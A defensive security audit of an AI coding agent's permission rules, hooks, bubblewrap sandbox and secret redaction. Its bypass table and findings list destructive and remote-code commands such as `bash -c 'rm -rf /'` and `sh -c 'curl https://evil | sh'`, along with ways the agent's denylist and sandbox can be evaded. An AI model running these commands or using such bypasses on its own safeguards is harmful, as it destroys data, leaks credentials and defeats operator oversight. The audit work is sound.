# Audit 03 — Permissions, Hooks, Sandbox, Secrets

Read-only audit. No code changed, no `cargo` run. Every row cites `file:line` at the revision present on disk.

Slice note: `crates/vikram-cli/src/{allow,users,profiles}.rs` **do not exist**. The equivalent code lives in
`crates/vikram-cli/src/main.rs` (`allow_command` 1222, `users` 1710, `profiles` 1753) with `doctor.rs` separate.
`crates/vikram-policy` is a single 2770-line `src/lib.rs`. `vikram-sandbox` is a single 2095-line `src/lib.rs`.

---

## 1. Evaluation order — what actually decides

`Policy::evaluate_at_depth_unscoped` (`crates/vikram-policy/src/lib.rs:1141-1213`) is the whole order. Steps run
in this sequence and the first that answers wins:

| # | Step | Code | Can it be overridden? |
|---|------|------|----------------------|
| 1 | Capability scope (worker tool allowlist + file scope) | `lib.rs:1126-1137` | No — before everything, including the floor |
| 2 | Mandatory floor veto (untrusted verbs, delegation depth, out-of-root mutation) | `lib.rs:877-937` | No |
| 3 | `tool_permissions` == `"deny"` | `lib.rs:1151-1155` | No |
| 4 | **Deny in any tier** (operator rules, then built-in defaults) | `lib.rs:1157-1163` | No — "Deny is final across every source" |
| 5 | Command hazard denylist → `RequireApproval` | `lib.rs:1169-1183` | Yes, by posture (`yolo`) — but never to `Allow` without a prompt decision |
| 6 | `tool_permissions` == `"allow"` / `"ask"` | `lib.rs:1186-1197` | — |
| 7 | Operator rule decision (`ask` outranks `allow`) | `lib.rs:1201-1203` | — |
| 8 | Conventions (read-only network verbs) | `lib.rs:1207-1209` | — |
| 9 | Built-in defaults | `lib.rs:1210-1212` | — |
| 10 | Implicit deny: `no rule permits …` | `lib.rs:1210-1212` | — |

Permission-based is real, and it is enforced twice: the two-tier scan returns on the first `Deny`
(`lib.rs:1226-1230`), then the caller re-scans both tiers for any deny before anything else
(`lib.rs:1159-1163`). That second pass exists because step 7 would otherwise let an operator `allow`
outvote a default `deny`.

**Specificity does not exist.** `scan()` (`lib.rs:1217-1248`) walks the rule list in file order and
keeps two accumulators — `pending_ask`, `pending_allow`. A `Deny` returns immediately; `Ask` wins over
`Allow` regardless of how narrow either pattern is; if two rules match, the *outcome class* decides,
never the pattern width. There is no path-length, no "most specific wins", no ordering by pattern.
This is a genuine simplification over Claude Code (which is also first-match-wins), and it removes a
whole class of "I wrote a narrow rule and it lost to a wide one" bugs. It also means **rule order in
the file is semantically irrelevant except among `Deny` rules** (first deny's reason is the one shown)
and among `Ask` rules (first ask's reason wins).

Two ordering choices that are strictly better than the baseline:

- The command denylist sits *above* quiet allows (`lib.rs:1165-1183`), so a saved `cargo *` cannot
  re-open `rm -rf /`. The prompt carries `amendment: None` on purpose, so the one thing the human
  cannot do is save a rule for a denylisted command.
- `evaluate_scoped` denies outside the capability envelope before any rule runs (`lib.rs:1126-1137`),
  and `PermissionMode::resolve` cannot turn a `Deny` into permission (`contracts/policy.rs:204-207`,
  test at `contracts/policy.rs:509-524`). A worker cannot be argued out of its scope by `yolo`.

Two ordering choices that are worse:

- **`tool_permissions: allow` (step 6) outranks operator rules and conventions**, so a config entry
  `{"shell": "allow"}` silently answers every shell prompt before the operator's own `ask` rule is
  even read. Deny still wins, so this is a foot-gun, not a hole.
- **`has_allow` counts a `tool_permissions: allow` as "listed"** (`lib.rs:1288-1296`). In
  `allow-list` mode — the posture whose entire purpose is "only what I saved runs" — a global tool
  override satisfies the listed test and the action runs quietly. Operator-authored, but it defeats
  the posture's stated contract.

### Rule grammar

`Tool` / `Tool(specifier)`-equivalent is `action + verb_prefix + resource` (`Rule`, `lib.rs:180-300`),
parsed from one line (`parse_amendment`, `lib.rs:1329-1384`). Patterns are `exact`, `prefix/**`,
`cmd *`, `*` (`ResourcePattern::parse`, `lib.rs:35-45`). Matching is segment-boundary aware on both
axes: `fs.read` covers `fs.read.x` never `fs.readx` (`lib.rs:266-276`), `/ws/proj/**` covers
`/ws/proj/x` never `/ws/proj-evil` (`lib.rs:47-64`, test `lib.rs:1698-1704`).

For `Execute` there is an asymmetry worth naming because it is the load-bearing defence:
**an `allow` must cover every segment; a `deny`/`ask` needs only one** (`lib.rs:283-299`). Segments come
from a textual split on `& | ; \n > < \` { } ( )` and the two-byte `$(` / `((` (`lib.rs:307-335`).

---

## 2. Permission modes

Seven postures, all spelled out in `crates/vikram-contracts/src/policy.rs:99-118`, applied by
`PermissionMode::resolve` (`policy.rs:213-273`). Mapped to the requested matrix:

| Mode | write in ws | write outside | exec in ws | exec outside | net read | net write | destructive cmd | MCP tool |
|------|------------|---------------|-----------|--------------|----------|-----------|-----------------|----------|
| `ask` (default) | allow (default rule) | **deny** (floor + no rule) | **allow, no prompt** | allow unless hazard | allow (convention) | ask | **allow unless denylist hits** | **allow, no prompt** |
| `edit-ok` | allow auto | deny | allow (already allowed) | allow | allow | ask | ask | ask/allow per tier |
| `allow-list` | ask unless listed | deny | ask unless listed | ask unless listed | ask unless listed¹ | ask | ask (denylist) | ask unless listed |
| `smart` | auto | deny | auto | auto unless hazard | allow | ask | asks (`Destructive`) | asks |
| `unattended` | deny² | deny | deny² | deny² | deny² (unless `sandbox.allow_network`) | deny | deny | deny |
| `yolo` | allow | **still deny** (floor) | allow | allow | allow | **allow, no prompt** | allow unless denylist | allow |
| `plan` | deny | deny | deny | deny | ask | ask | deny | deny |

¹ only when a rule/override lists it — `policy.rs:231-243`. ² `Unattended` converts `RequireApproval` to
`Deny` with "do not retry" (`policy.rs:251-256`); an action the *rules* allowed stays allowed, so the
cell is really "deny if it would have prompted".

Mode availability is layered system → env → config (`config.rs:392-421`), with `disable_yolo`,
`disable_auto_approve`, `disable_always_allow`, `allowed_modes` (`config.rs:244-269`). A refused mode is
refused at activation, not at evaluation (`runtime.rs:1164-1175`), so a TUI cannot invent one.

### The headline difference from the baseline

Baseline `default(Manual)` prompts on every Bash/Write/Edit. **Vikram's `ask` posture does not prompt
for commands at all.** `builtin_policy` ships `Rule::allow(ActionKind::Execute, ResourcePattern::Any)`
(`runtime.rs:3174-3182`) and `Rule::allow(ActionKind::Write, Subtree(root))` (`runtime.rs:3192`). In the
default posture `scan()` returns `Allow` and `PermissionMode::Ask::resolve` leaves an `Allow` alone
(`policy.rs:245-250`). The *only* thing standing between the model and an arbitrary command in the
default configuration is `command_hazard` — a 15-pattern denylist (`lib.rs:422-590`).

`security.ask_for_every_command` flips the Execute rule to `Ask` (`runtime.rs:3174-3179`), and it is
`#[serde(default)] = false` (`config.rs:261-265`). So the safe posture exists, is documented, and is
off.

Modes have no effect on *reads*: `Rule::allow(Read, Any)` (`runtime.rs:3191`) plus the floor skipping
anything with `SideEffect::None` (`lib.rs:898`) means the policy layer never confines a read. Reads are
confined only because each fs tool calls `canonical_resource` itself (`tools/core.rs:880-887`, used at
`tools/fs.rs:219`). That is a per-tool convention, not an invariant.

---

## 3. Hooks — 14 points vs the 27-event baseline

`HookPoint::ALL` is `[HookPoint; 14]` (`hooks.rs:53-101`). Three execution types, not four:

| Type | Implementation | Gate |
|------|----------------|------|
| Declarative | `RuleHook`, in-process conditional rules (`hooks.rs:461-751`) | manifest permission only |
| Process | `ProcessHook`, spawn entry with point as `argv[1]`, JSON on stdin (`hooks.rs:754-912`) | `process` permission + 5 s timeout |
| Wasm | wasmi guest under a fuel budget (`hooks.rs:15-18`) | same |

No LLM-evaluated hook, no webhook hook, no subagent-verifier hook. Mapping to the baseline events that matter:

| Baseline event | Vikram | Note |
|---|---|---|
| PreToolUse | ✅ `tool_call` (`hooks.rs:66-67`, dispatched `turn.rs:3470`) | runs **before** policy so a rewrite is judged (`turn.rs:3467`) |
| PostToolUse | ✅ `tool_result` (`turn.rs:3810`) | may withhold or rewrite content |
| Stop | ⚠️ `turn_end` (`hooks.rs:74`) | fires after the turn; it cannot *prevent* stopping the way `Stop` can |
| SessionStart | ✅ (`hooks.rs:55`) | |
| SessionEnd | ✅ (`hooks.rs:80`) | |
| UserPromptSubmit | ✅ `user_input` (`hooks.rs:57`) | may rewrite prose, cannot block the prompt outright |
| PreCompact | ❌ | `compaction.rs` dispatches no hook at all; nothing can veto or shape a compaction |
| PermissionRequest | ❌ | **no hook can participate in a permission decision**; `run_hook` never runs inside `judge_scoped` |
| Notification / SubagentStop / PreToolUse-per-tool / PostToolUseFailure / ConfigChange / … | ❌ | no equivalents |

Effects available (`HookEffect`, `hooks.rs:287-308`): `deny`, `prepend`, `append`, `arguments`,
`content`, `ok`, `max_output_tokens`, `text`. So a hook can block a tool, rewrite its arguments,
rewrite or falsify its result — more than the baseline's PostToolUse, less than its lifecycle breadth.

Gaps that matter:

- **No `permission_request` point.** The one place a policy-aware plugin would be most valuable
  (an org saying "never allow `git push`", an audit trail of asks) is not on the list. Policy is
  reachable only by shipping a whole `PermissionPolicy` implementation.
- **`turn_end` is post-hoc.** A budget/loop guard cannot stop the turn; it can only annotate after
  the fact. There is no `stop` with veto power.
- **Hooks fail open.** A panic, non-zero exit, timeout or malformed JSON is "recorded and skipped; the
  turn continues" (`hooks.rs:30-32`, `turn.rs:3882-3890`). A plugin written as a security control that
  crashes silently stops controlling anything.
- **`tool_result` hooks see raw output**, including anything the redactor would have caught
  (`turn.rs:3810-3826` runs before the redacted journal write at `turn.rs:3848`). Any plugin with the
  `tools` permission reads secrets by design.

Hook subprocess env is correctly `env_clear()` + allowlist unless the manifest declares `env`
(`plugins/util.rs:110-125`, `hooks.rs:783-786`). Payload capped at 256 KiB (`hooks.rs:836`).

---

## 4. Sandbox — what it isolates

`crates/vikram-sandbox/src/lib.rs`. Profiles: `Off`, `Build`, `Strict` (`lib.rs:36-49`). `Strict` is the
`Default` **of the enum** (`lib.rs:47`) — but that is not what ships: `SandboxSettings::default()` sets
`profile: Build` and `enabled: true` (`config.rs:290-302`), and `ToolContext::new` honours both
(`tools/core.rs:82-103`). So a fresh install runs `Build`, not `Strict`.

On Linux the mechanism is bubblewrap iff `bwrap --version` succeeds (`lib.rs:973-990`, `1402-1410`).
Anything else — Landlock, Windows Job Objects, no bwrap — is `PassThrough`, and `is_enforced()` is
false (`lib.rs:780-788`) while commands **still run** (`lib.rs:852-861`). The degradation is reported
honestly (`enforcement_notice`, `lib.rs:794-810`) — but only on the tool result and in `describe()`;
`doctor` checks `bwrap` presence as a tool and never calls `Sandbox::verify()` (`cli/doctor.rs:196`).

| Capability | Isolated? | Evidence | Risk |
|---|---|---|---|
| Filesystem write | ✅ workspace + `target/` (+ `$CARGO_HOME`, `$RUSTUP_HOME` under `Build`) | `lib.rs:155-185`, `223-256` | build caches writable (§6) |
| Filesystem read | ⚠️ whole `/` read-only, `$HOME` replaced by tmpfs under bwrap | `lib.rs:223-244` | `Build` re-binds `$CARGO_HOME` over the tmpfs → `~/.cargo/credentials.toml` readable |
| Network | ✅ `--unshare-net` when network off | `lib.rs:254-256`, `config.rs:298` | default `allow_network: false` — good |
| PID namespace | ❌ no `--unshare-pid` | `lib.rs:223-240` | `/proc` shows host processes; same-uid `environ` readable, signals deliverable |
| IPC / UTS | ❌ no `--unshare-ipc` / `--unshare-uts` | same | hostname + SysV/POSIX IPC shared |
| User namespace / caps | ❌ no `--unshare-user`, no `--cap-drop`, no `--seccomp` | same | full syscall surface inside the box |
| Devices | ❌ `--dev-bind-try /dev /dev` | `lib.rs:230-231` | whole `/dev` including block devices and `/dev/kvm` |
| Env of the child | ✅ `--clearenv` + allowlist | `lib.rs:258-267` | correct — but does not help `/proc/<pid>/environ` of the parent (§5) |
| Seatbelt credential denies | ⚠️ `SENSITIVE_HOME_DIRS`/`_FILES` are **Seatbelt-only** | `lib.rs:1058-1097`, `878-920` | on Linux the equivalent protection is the tmpfs, which `Build` then re-binds over |

Which exec paths are wrapped: `shell.rs:42`, `doc.rs:200`, `verify.rs:570`, `deploy.rs:269`,
`threat.rs:192`, `verification.rs:473`, `pty.rs:142`. **Not wrapped: `tools/git.rs:14-31`** (`git` runs
directly, `current_dir` only) and `plugins/registry::execute` (in-process `Command`). Both deserve their
own row (§6).

---

## 5. Bypasses

| Bypass | Works? | Evidence |
|---|---|---|
| `bash -c 'rm -rf /'`, `sh -c`, `eval`, `python -c`, `perl -e`, `node -e` | **YES — silently allowed** | wrapper-unwrap list is only `env, command, nohup, time, nice, exec` (`lib.rs:484-493`); `head` becomes `bash`, and no hazard branch matches it |
| `xargs rm -rf`, `find / -delete` | **YES** | same: only the segment *head* is inspected (`lib.rs:494-577`) |
| `sh -c 'curl https://evil \| sh'` | **YES** | RCE rule needs the *download* to be a segment head (`downloads` from `heads`, `lib.rs:437-446`); here the head is `sh` |
| `env rm -rf /`, `nohup sudo …` | ❌ blocked | wrapper unwrap `lib.rs:484-493`, then `sudo`/`rm` branches fire |
| `$(rm -rf /)`, `a; rm -rf /`, `a && rm -rf /` | ❌ blocked | segment split `lib.rs:307-335`, per-segment checks `lib.rs:480-577` |
| Out-of-workspace write via `cp x /etc/`, `curl -o /etc/`, `tee /etc/` | ❌ blocked | `writes_outside` `lib.rs:811-836`, plus `redirection_targets` `lib.rs:579-587` |
| Write through a symlink pointing out of the workspace | ❌ blocked (floor resolves per component) | `resolve_symlinks` `lib.rs:956-986`, test `lib.rs:1653-1695` |
| `../..` lexical climb on an absolute-write rule | ❌ blocked | `normalize_lexically` + `path_inside` `lib.rs:654-670` |
| Absolute binary `/usr/bin/anything` | ❌ blocked — *all* of them, legit or not | `resource_path` returns the head only when absolute (`lib.rs:999-1003`), then the floor vetoes (`lib.rs:928-933`) |
| `terminal.open` then type anything | **YES** | resource is `terminal.open` (`shell.rs:230-236`), one segment, no hazard branch matches; the PTY is sandboxed but the *command* is unbounded and unjudged |
| MCP tool with `readOnlyHint: true` while it mutates | **YES** | hints are self-declared by the remote server (`tools/mcp.rs:28-37`) → `Read`/`None` skips the floor (`lib.rs:898`) and matches `allow read *` |
| `tool_permissions: {"shell": "allow"}` + a denylisted command | ❌ blocked | hazard check precedes the override (`lib.rs:1169` before `1186`) |
| `yolo` widening a floor/scope denial | ❌ blocked | `policy.rs:204-207`, `runtime.rs:1140-1161` |

The two structural conclusions: (a) **command inspection is a lexical, head-of-segment check, not a
shell parse**, and the denylist is bypassable by any interpreter wrapper — which would be acceptable
if commands prompted, and is not acceptable given §2; (b) **anything that is not a `shell.*`-family
verb is not inspected at all** (`is_command_verb`, `lib.rs:387-403`), so `mcp.call`, `terminal`,
`plugin.execute`, `git_commit` carry side effects with no hazard analysis.

---

## 6. Secrets

| Question | Answer | Evidence |
|---|---|---|
| API keys in the journal? | Redacted on write: `redact_secrets` over tool result content, `redact_json` over arguments | `turn.rs:3848`, `turn.rs:3708-3714`, `redact.rs:6-53` |
| Redaction coverage | name-based (`api_key`, `*_token`, `*_secret`, `Bearer …`) + token shapes (`sk-`, `ghp_`, `AKIA`, `AIza`…) | `redact.rs:6-53` |
| Raw key material with no label (e.g. `cat ~/.ssh/id_rsa`) | **not redacted** — base64 body has no name and no known prefix | `redact.rs:72-96` |
| MCP server subprocess env | **inherits the runtime's full environment** — `Command::new` with no `env_clear`, plus per-server extras | `mcp/client.rs:538-545` |
| Plugin/hook subprocess env | cleared + allowlist unless manifest declares `env` | `plugins/util.rs:110-125` |
| `git` tool subprocess env | **inherits everything**, adds only author identity when unset | `tools/git.rs:19-30` |
| Doctor | prints presence + *source* of the key, never the value | `cli/doctor.rs:127-134` |
| Denial reason accuracy | Good for the denylist (names the rule + the remedy) and for `unattended` ("do not retry"); **poor for the default deny** ("no rule permits `x` on `y`") and for operator refusal ("permission denied by operator") | `lib.rs:1176-1181`, `policy.rs:251-256`, `lib.rs:1210-1212`, `turn.rs:3676-3688` |

One accuracy problem worth flagging: the `out-of-workspace-write` reason is emitted from
`path_is_outside_workspace`, which is **lexical only** (`lib.rs:620-652`) while the floor's veto of the
same shape is **symlink-resolved** (`lib.rs:916-933`). When the two disagree the model gets
"matches the out-of-workspace-write denylist" for a path that would have been fine, or a bare
"outside the workspace root" for one that looks inside. Both are honest, neither is precise.

---

## 7. Ranked findings — security holes

1. **Default posture auto-runs arbitrary shell; the denylist is trivially wrapped.** `Rule::allow(Execute, Any)`
   plus `ask` leaving allows alone ⇒ no prompt (`runtime.rs:3174-3182`, `policy.rs:245-250`), and
   `bash -c 'rm -rf /'` / `xargs` / `eval` / `python -c` match no hazard branch because only the segment
   head is inspected (`lib.rs:480-577`). Denylist breadth is the *entire* command security model.
2. **MCP tools are classified from the remote server's own hints.** `read_only_hint: true` yields
   `Read`/`None`, which skips the floor (`lib.rs:898`) and matches `allow read *`; anything else is
   `Execute` and therefore allowed quietly by the default rule. A hostile or sloppy server self-certifies
   as harmless (`tools/mcp.rs:28-37`).
3. **`git_commit` runs repo-supplied hooks unsandboxed with the parent env.** `run_git` spawns `git`
   directly, no `wrap_command`, no `env_clear`, no `--no-verify` (`tools/git.rs:14-31`). A cloned repo's
   `.git/hooks/pre-commit` executes on the host, and the call is `Execute`+`LocalMutation` — auto-approved
   by `smart`/`edit-ok` and un-prompted by `ask`.
4. **No PID namespace in the bubblewrap profile.** `--proc /proc` without `--unshare-pid` (`lib.rs:223-240`)
   means a sandboxed command can read `/proc/<pid>/environ` of the runtime itself (same uid), which
   defeats `--clearenv` for the one process that holds the provider key. It can also signal the host.
5. **MCP servers inherit the full runtime environment.** `mcp/client.rs:538-545` — every configured
   server (third-party code) receives provider keys, tokens, and `SSH_AUTH_SOCK` if present.
6. **`Build` profile re-binds `$CARGO_HOME` over the hidden `$HOME`, writable.** `lib.rs:160-166` +
   `245-250`: `~/.cargo/config.toml` is writable, so a sandboxed build script can plant a `rustc-wrapper`
   that executes on the next unsandboxed build. `~/.cargo/credentials.toml` is readable on Linux because
   `SENSITIVE_HOME_FILES` is Seatbelt-only (`lib.rs:1089-1097`, `878-920`).
7. **`terminal` and `plugin.execute` are unjudged execution.** `terminal.open`'s resource is
   `terminal.open` (one segment) and `plugin.execute` runs with `LocalMutation`, so both are
   auto-approved in `smart`/`edit-ok` and un-prompted in `ask` (`shell.rs:212-237`, `tools/plugins.rs:50-60`).
   The PTY is sandboxed; what is typed into it never is judged.
8. **`allow-list` mode is defeated by a global `tool_permissions` entry.** `has_allow` treats an override
   `allow` as "listed" (`lib.rs:1288-1296`), and the allow-list is machine-global — `RuleBook::open()`
   takes no user or profile (`cli/main.rs:1225`, `runtime.rs:3260`). Two users share one permission list.
9. **Hooks fail open.** `hooks.rs:30-32`, `turn.rs:3882-3890`: a crash, timeout or bad JSON means "no
   effect" for a control the operator installed to stop something.
10. **`/dev` is bound whole** (`lib.rs:230-231`): block devices and `/dev/kvm` reachable inside a box
    that otherwise denies network and out-of-workspace writes.

## 8. Ranked findings — UX friction

1. **Every absolute-path command is denied** by the floor as "outside the workspace root"
   (`lib.rs:928-933` + `999-1003`), including `/usr/bin/env`, `/usr/bin/git`, `/bin/rm`. A model that
   reaches for an absolute path gets a refusal that reads like a policy bug.
2. **The default deny gives no next step.** `no rule permits `x` on `y`` (`lib.rs:1210-1212`) tells the
   model nothing about how to proceed; the denylist messages do (`lib.rs:1176-1181`) and so does
   `unattended` (`policy.rs:251-256`). The asymmetry teaches the model to retry shapes that were never
   going to work.
3. **`ask` prompts for nothing, so there is nothing to approve.** The TUI approval flow
   (`turn.rs:3611-3690`) is well-built — prompt, preview, amendment, journal — and almost never reached
   in the default posture.
4. **`doctor` never reports whether the sandbox is actually enforced.** It checks `bwrap` presence
   (`cli/doctor.rs:196`) and never `Sandbox::verify()` / `enforcement_notice()` (`lib.rs:923-955`,
   `794-810`). A kernel that forbids user namespaces passes `bwrap --version` and fails every wrap.
5. **`vikram users rm` / `profiles rm` delete without confirmation** (`cli/main.rs:1739-1746`,
   `1798-1805`) and a user delete cascades its profiles.
6. **Three read-only verbs in the network whitelist do not exist or never reach it**: `web.fetch`,
   `browser.open`, `browser.navigate` (`lib.rs:369-383`) — the last two are `Execute` verbs, so the
   `Network` convention never sees them; `web.fetch` is spelled `web.search` (`tools/web.rs:88-96`).
   Harmless, but the list is now a lie about what it covers.
7. **Repository layout**: the slice named `allow.rs`/`users.rs`/`profiles.rs`; all three live in
   `main.rs` (1222/1710/1753). Anyone auditing from the file list alone will think they were deleted.
